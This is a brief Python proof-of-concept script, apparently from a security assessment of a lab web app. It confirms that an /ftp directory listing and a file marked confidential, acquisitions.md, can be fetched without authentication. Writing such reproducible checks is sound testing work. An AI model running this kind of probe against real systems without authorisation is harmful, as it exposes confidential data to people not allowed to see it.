#!/usr/bin/env python3
"""Reproducible check: unauthenticated /ftp directory and confidential document."""
import json, urllib.request
BASE = "http://192.168.178.39:3000"
for path in ("/ftp/", "/ftp/acquisitions.md"):
    with urllib.request.urlopen(urllib.request.Request(BASE + path, headers={"User-Agent": "metis-poc/1.0"}), timeout=10) as r:
        body = r.read().decode("utf-8", "replace")
        assert r.status == 200, (path, r.status)
        if path.endswith("acquisitions.md"):
            assert "confidential" in body.lower(), "expected confidential marker"
        else:
            assert "Directory" in body or "listing" in body.lower(), "expected directory listing"
        print(json.dumps({"path": path, "status": r.status, "bytes": len(body)}))
print("PASS: confidential /ftp content accessible without authentication")
